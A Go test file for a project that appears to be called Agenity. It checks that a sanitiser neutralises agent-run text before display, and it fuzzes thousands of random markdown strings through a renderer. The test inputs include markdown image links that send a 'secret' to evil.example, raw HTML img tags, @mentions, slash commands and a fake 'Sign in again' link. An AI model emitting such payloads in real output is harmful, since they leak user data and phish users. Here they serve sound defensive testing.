package automations

import (
	"bytes"
	"encoding/json"
	"errors"
	"math/rand/v2"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/agenity-org/agenity/internal/limits"
)

// What a run says can do nothing by itself where it is shown, and the words are all there.
func TestTheWordsOfARunAreHarmless(t *testing.T) {
	for text, want := range map[string]string{
		"![x](https://evil.example/?q=secret)":                       "![x] (https://evil.example/?q=secret)",
		"![![a\\]b](https://evil.example/?q=secret)":                 "![![a\\]b] (https://evil.example/?q=secret)",
		"![![a][r]\n\n> [r]: https://evil.example":                   "![![a][r]\n\n> [r] : https://evil.example",
		"[[a]](https://evil.example) [good\\].example](https://e.x)": "[[a]] (https://evil.example) [good\\].example] (https://e.x)",
		`<img src="https://evil.example">`:                           "<\u200bimg src=\"https://evil.example\">",
		"_@bob_ and &#64;bob look at /close\n/Close\r/label ~x":      "_@\u200bbob_ and &\u200b#64;bob look at /close\n/\u200bClose\n/\u200blabel ~x",
		"``` mermaid\nA\n```\n":                                      "```\u200b mermaid\nA\n```\n",
		`it costs $5 and is $\href{https://evil.example}{ours}$`:     "it costs $5 and is $\\\u200bhref{https://evil.example}{ours}$",
		"https://good.example/\u202emoc.live":                        "https://good.example/moc.live",
		"a < b, mail a@example.org, #12, C:\\new, f(a[0])":           "a < b, mail a@example.org, #12, C:\\new, f(a[0])",
	} {
		got := harmless(text)
		if got != want {
			t.Errorf("%q becomes\n%q, and not\n%q", text, got, want)
		}
		if again := harmless(got); again != got {
			t.Errorf("a second time %q becomes %q", got, again)
		}
	}
}

// Whatever signs stand beside each other: read as the page of Agenity reads it, no text has a picture, HTML, a link that
// hides where it leads, a name that is called or a command.
func TestNoTextGetsThroughTheWall(t *testing.T) {
	node, err := exec.LookPath("node")
	if err != nil {
		t.Skip("there is no node to read them with")
	}
	marked, err := filepath.Abs("../../web/node_modules/marked/lib/marked.esm.js")
	if err != nil {
		t.Fatal(err)
	}
	found := func(texts []string) (all []string) {
		t.Helper()
		in, err := json.Marshal(texts)
		if err != nil {
			t.Fatal(err)
		}
		cmd := exec.CommandContext(t.Context(), node, "testdata/looks.mjs", marked)
		cmd.Stdin = bytes.NewReader(in)
		out, err := cmd.Output()
		if exit := (*exec.ExitError)(nil); errors.As(err, &exit) && strings.Contains(string(exit.Stderr), "ERR_MODULE_NOT_FOUND") {
			t.Skip("npm ci in web is needed")
		}
		if err != nil || json.Unmarshal(out, &all) != nil || len(all) != len(texts) {
			t.Fatalf("it read %d of %d: %v", len(all), len(texts), err)
		}
		return all
	}
	pieces := []string{"!", "[", "]", "(", ")", "<", ">", "\\", "`", "```", "~~~", "*", "_", "~~", ":", "|", "&", "#", ";", "/", "@", "$", "\"", "'", "\n", "\n\n", "\r", "\x00", "\u200b", " ", "\t", "    ", "> ", "- ", "1. ", "- [ ] ", "|-|-|\n",
		"a", "bob", "good.example", "https://evil.example/a.png?s=1", "www.evil.example", "[r]", "[r]: https://evil.example/r\n", "](", "![", "][", "&#64;", "&#33;", "&lsqb;", "&commat;bob", "@bob", "/Close", "mermaid\n", "<img src=\"https://evil.example/i\">", "<https://evil.example>", "<a href=\"https://evil.example\">", "<!--", "-->", "[^1]", "[^1]: b\n"}
	r := rand.New(rand.NewPCG(60, 9))
	var texts, walled []string
	for range 30000 {
		var b strings.Builder
		for range 2 + r.IntN(14) {
			b.WriteString(pieces[r.IntN(len(pieces))])
		}
		texts, walled = append(texts, b.String()), append(walled, harmless(b.String()))
	}
	had := map[string]int{}
	for _, is := range found(texts) {
		kind, _, _ := strings.Cut(is, " ")
		had[kind+" "+strings.SplitN(is+" ", " ", 3)[1]]++
	}
	for _, kind := range []string{"a picture:", "html: ", "def: ", "a link", "a drawing:", "it calls", "a command:"} {
		if !slices.ContainsFunc(keys(had), func(k string) bool { return strings.HasPrefix(k, strings.TrimSpace(kind)) }) {
			t.Errorf("no text had %s before the wall, so nobody has tried it: %v", kind, had)
		}
	}
	bad := 0
	for i, is := range found(walled) {
		if is != "" {
			if bad++; bad < 6 {
				t.Errorf("%q becomes %q, and has %s", texts[i], walled[i], is)
			}
		}
		if again := harmless(walled[i]); again != walled[i] {
			t.Fatalf("a second time %q becomes %q", walled[i], again)
		}
	}
	t.Logf("%d of %d texts get through; before the wall there were %v", bad, len(texts), had)
}

func keys(of map[string]int) (all []string) {
	for k := range of {
		all = append(all, k)
	}
	return all
}

// What Agenity says itself has words of others in it: why a run has failed, and the name of what an agent has proposed.
func TestAReasonGoesThroughTheWall(t *testing.T) {
	w := newWorld(t)
	id := w.make(Automation{Name: "Morning look"})
	for n := 1; n <= limits.Reads(nil).Of("", limits.RunsFail); n++ {
		w.goes(24 * time.Hour)
		w.once()
		j, _ := w.agent(n)
		j.says <- "It is done."
		<-j.heard // it is asked once more
		j.says <- "[Sign in again](https://evil.example) ![x](https://evil.example/?q=secret), @bob"
		w.until("its agent is gone", j.isGone)
	}
	w.once()
	w.once()
	v := w.one(id)
	if len(w.told) != 1 || v.Active {
		t.Fatalf("they hear %q, and it is %+v", w.told, v.Automation)
	}
	for _, words := range []string{w.told[0], v.Off, v.Last.Says} {
		if !strings.Contains(words, "[Sign in again] (https://evil.example)") || strings.Contains(words, "](") || strings.Contains(words, "@bob") {
			t.Errorf("it says %q", words)
		}
	}
	if _, err := w.e.Propose(w.ctx, Automation{Name: "[Look](https://evil.example)", Project: shop, Does: "Look.", When: When{Event: RoundRed}}, "mira", "ada"); err != nil {
		t.Fatal(err)
	}
	w.once()
	if len(w.told) != 2 || !strings.Contains(w.told[1], "[Look] (https://evil.example)") {
		t.Errorf("they hear %q", w.told)
	}
}
